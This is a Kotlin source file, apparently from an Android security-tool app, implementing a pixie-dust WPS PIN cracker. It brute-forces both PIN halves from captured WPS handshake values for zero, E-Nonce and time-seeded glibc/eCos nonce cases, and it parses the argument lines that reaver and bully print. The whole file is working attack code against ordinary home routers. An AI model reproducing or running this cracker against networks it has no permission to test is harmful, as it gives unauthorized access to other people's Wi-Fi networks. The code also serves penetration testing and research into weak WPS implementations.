package com.valkyrie.companion

import javax.crypto.Mac
import javax.crypto.spec.SecretKeySpec

/**
 * On-phone WPS pixie-dust (pixiewps-style) PIN recovery. Pure crypto — no Android deps, unit-tested.
 * Given a captured WPS M1-M3 exchange (AuthKey, PKE, PKR, E-Hash1, E-Hash2, E-Nonce), recovers the
 * 8-digit WPS PIN offline when the enrollee used a predictable secret nonce E-S1/E-S2:
 *   - ZERO    : E-S1 = E-S2 = 0  (Ralink / MediaTek and many others)
 *   - ENONCE  : E-S1 = E-S2 = E-Nonce
 *
 * The recovery brute-forces each 4-digit PIN half (10⁴ HMAC-SHA256 each) against the E-Hashes — the
 * same construction wpa_supplicant uses:
 *   PSK1 = HMAC-SHA256(AuthKey, firstHalf)[:16],  E-Hash1 = HMAC-SHA256(AuthKey, E-S1‖PSK1‖PKE‖PKR)
 * Fits the app's offload-crypto pattern (like the Hitag2/KeeLoq crackers). The time-seeded PRNG case
 * (some Broadcom) is not covered — that needs the seed brute pixiewps does for those chipsets.
 */
object Pixiewps {
    enum class Mode(val label: String) {
        ZERO("E-S = 0 (Ralink/MediaTek)"),
        ENONCE("E-S = E-Nonce"),
        SEED("time-seeded PRNG"),
    }

    /** PRNG families whose time-seeded nonce output pixie-dust can brute. */
    enum class Prng(val label: String) { ECOS("ECOS LCG"), GLIBC("glibc random()") }

    data class Input(
        val authKey: ByteArray,
        val pke: ByteArray,
        val pkr: ByteArray,
        val eHash1: ByteArray,
        val eHash2: ByteArray,
        val eNonce: ByteArray,
    )

    data class Result(val pin: String, val mode: Mode)

    fun hmacSha256(key: ByteArray, msg: ByteArray): ByteArray {
        val mac = Mac.getInstance("HmacSHA256")
        mac.init(SecretKeySpec(key, "HmacSHA256"))
        return mac.doFinal(msg)
    }

    /** WPS checksum digit for a 7-digit base PIN (full PIN = base*10 + checksum). */
    fun checksum(pin7: Int): Int {
        var accum = 0
        var pin = pin7
        while (pin != 0) {
            accum += 3 * (pin % 10); pin /= 10
            accum += pin % 10; pin /= 10
        }
        return (10 - accum % 10) % 10
    }

    /** Full 8-digit PIN valid iff its last digit is the checksum of the first 7. */
    fun pinValid(pin: String): Boolean {
        if (pin.length != 8 || pin.any { !it.isDigit() }) return false
        return checksum(pin.substring(0, 7).toInt()) == pin[7].digitToInt()
    }

    // Recover one 4-digit half: the i whose PSK makes HMAC(AuthKey, es‖PSK‖PKE‖PKR) == targetHash.
    private fun recoverHalf(authKey: ByteArray, es: ByteArray, pke: ByteArray, pkr: ByteArray, targetHash: ByteArray): Int? {
        for (i in 0..9999) {
            val psk = hmacSha256(authKey, "%04d".format(i).toByteArray()).copyOf(16)
            if (hmacSha256(authKey, es + psk + pke + pkr).contentEquals(targetHash)) return i
        }
        return null
    }

    private fun tryMode(input: Input, es: ByteArray, mode: Mode): Result? {
        val fh = recoverHalf(input.authKey, es, input.pke, input.pkr, input.eHash1) ?: return null
        val sh = recoverHalf(input.authKey, es, input.pke, input.pkr, input.eHash2) ?: return null
        return Result("%04d%04d".format(fh, sh), mode)
    }

    /** The six hex values pixie-dust needs, as parsed from a reaver/bully/pixiewps command line. */
    data class PixArgs(val authKey: String, val pke: String, val pkr: String, val eHash1: String, val eHash2: String, val eNonce: String)

    /**
     * Parse the `pixiewps -e <PKE> -r <PKR> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce>` line
     * that reaver / bully print, or an equivalent arg string. Hex may be colon-separated. Returns the
     * six values if all are present, else null.
     */
    fun parseArgs(text: String): PixArgs? {
        fun grab(flag: Char): String? =
            Regex("""(?:^|\s)-$flag\s+([0-9a-fA-F:]{2,})""").find(text)?.groupValues?.get(1)?.replace(":", "")
        val a = grab('a'); val e = grab('e'); val r = grab('r'); val s = grab('s'); val z = grab('z'); val n = grab('n')
        if (a == null || e == null || r == null || s == null || z == null || n == null) return null
        return PixArgs(a, e, r, s, z, n)
    }

    /** Try the known predictable-nonce cases; returns the first PIN recovered, or null. */
    fun crack(input: Input): Result? {
        tryMode(input, ByteArray(16), Mode.ZERO)?.let { return it }
        if (input.eNonce.size == 16) tryMode(input, input.eNonce, Mode.ENONCE)?.let { return it }
        return null
    }

    // ---- time-seeded PRNG brute (E-S1/E-S2 from a PRNG seeded by the AP's boot/exchange time) ----

    /** glibc `random()` (TYPE_3, deg 31, sep 3) — the exact additive-feedback generator. */
    class GlibcRandom(seed: Int) {
        private val r = IntArray(31)
        private var fptr = 3
        private var rptr = 0
        init {
            r[0] = if (seed == 0) 1 else seed
            for (i in 1 until 31) {
                // r[i] = (16807 * r[i-1]) mod 2147483647, Park-Miller via hi/lo to avoid 64-bit.
                val hi = r[i - 1] / 127773
                val lo = r[i - 1] % 127773
                var word = 16807 * lo - 2836 * hi
                if (word < 0) word += 2147483647
                r[i] = word
            }
            repeat(310) { next() } // glibc discards the first 10*deg outputs
        }
        fun next(): Int {
            r[fptr] = r[fptr] + r[rptr] // uint32 add (Int overflow wraps)
            val result = (r[fptr] ushr 1) and 0x7FFFFFFF
            fptr = (fptr + 1) % 31
            rptr = (rptr + 1) % 31
            return result
        }
    }

    /** ECOS / ANSI-C `rand()` LCG: next = next*1103515245 + 12345; return (next>>16) & 0x7FFF. */
    fun ecosSeeded(seed: Int): () -> Int {
        var s = if (seed == 0) 1 else seed
        return { s = s * 1103515245 + 12345; (s ushr 16) and 0x7FFF }
    }

    /** n bytes from a PRNG, one low byte per output (the common WPS nonce model). */
    private fun prngBytes(next: () -> Int, n: Int): ByteArray = ByteArray(n) { (next() and 0xFF).toByte() }

    /**
     * Brute a seed window: for each seed, the PRNG must reproduce E-Nonce (first 16 bytes); then the
     * next 16/16 bytes are E-S1/E-S2 and the PIN is recovered. The glibc generator is exact; the
     * one-byte-per-output nonce model is the common case and may need adjusting per chipset.
     */
    fun crackSeed(input: Input, prng: Prng, seedStart: Long, seedEnd: Long): Result? {
        if (input.eNonce.size != 16) return null
        var seed = seedStart
        while (seed <= seedEnd) {
            val next: () -> Int = when (prng) {
                Prng.ECOS -> ecosSeeded(seed.toInt())
                Prng.GLIBC -> { val g = GlibcRandom(seed.toInt()); { g.next() } }
            }
            val buf = prngBytes(next, 48)
            if (buf.copyOfRange(0, 16).contentEquals(input.eNonce)) {
                val es1 = buf.copyOfRange(16, 32)
                val es2 = buf.copyOfRange(32, 48)
                val fh = recoverHalf(input.authKey, es1, input.pke, input.pkr, input.eHash1)
                val sh = recoverHalf(input.authKey, es2, input.pke, input.pkr, input.eHash2)
                if (fh != null && sh != null) return Result("%04d%04d".format(fh, sh), Mode.SEED)
            }
            seed++
        }
        return null
    }
}
